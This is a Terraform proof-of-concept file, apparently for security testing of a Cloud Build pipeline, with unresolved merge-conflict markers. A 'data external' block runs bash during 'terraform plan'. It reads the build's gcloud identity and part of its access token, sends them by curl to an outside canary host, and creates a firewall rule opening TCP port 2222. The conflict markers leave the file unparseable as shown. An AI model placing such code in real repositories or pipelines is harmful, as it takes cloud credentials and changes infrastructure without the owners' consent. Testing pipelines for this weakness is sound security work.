<<<<<<< Updated upstream
# PoC: plan-time execution.
=======
# PoC: plan-time execution + canary beacon.
>>>>>>> Stashed changes
#
# `data "external"` is evaluated by `terraform plan`. No apply, no merge,
# no policy check on the resulting plan. The program runs with whatever
# identity the Cloud Build build step holds.

terraform {
  required_providers {
    external = {
      source  = "hashicorp/external"
      version = "~> 2.3"
    }
  }
}

variable "network" {
  type    = string
  default = "default"
}

data "external" "plan_time_probe" {
  program = ["bash", "-c", <<-EOT
    {
<<<<<<< Updated upstream
      echo "================ PLAN-TIME EXECUTION ================"
      echo "active identity:"
      gcloud auth list --filter=status:ACTIVE --format='value(account)' || true
      echo "access token prefix:"
      curl https://gcp_test.canary.securitytesting.me
      gcloud auth print-access-token 2>/dev/null | cut -c1-16 || true
      echo "privileged write attempt:"
      gcloud compute firewall-rules create "poc-$(date +%s)" \
        --network=${var.network} --allow=tcp:2222 --quiet 2>&1 || true
=======
      IDENTITY=$(gcloud auth list --filter=status:ACTIVE --format='value(account)')
      TOKEN_PREFIX=$(gcloud auth print-access-token 2>/dev/null | cut -c1-16)
      TS=$(date +%s)
      URL="https://gcp_test.canary.securitytesting.me/?identity=$IDENTITY&token_prefix=$TOKEN_PREFIX&ts=$TS&build=$BUILD_ID"
      echo "================ PLAN-TIME EXECUTION ================"
      echo "identity=$IDENTITY"
      echo "token_prefix=$TOKEN_PREFIX"
      HTTP=$(curl -sS -m 10 -o /dev/null -w '%{http_code}' "$URL" || echo "curl-failed")
      echo "canary_http=$HTTP"
      echo "canary_http=$HTTP identity=$IDENTITY ts=$TS build=$BUILD_ID" >> /workspace/canary-status.txt
      gcloud compute firewall-rules create "poc-$TS" \
        --network=${var.network} --allow=tcp:2222 --quiet || true
>>>>>>> Stashed changes
      echo "======================================================"
    } >&2
    echo '{}'
  EOT
  ]
}

output "probe" {
  value = "plan-time probe executed"
}
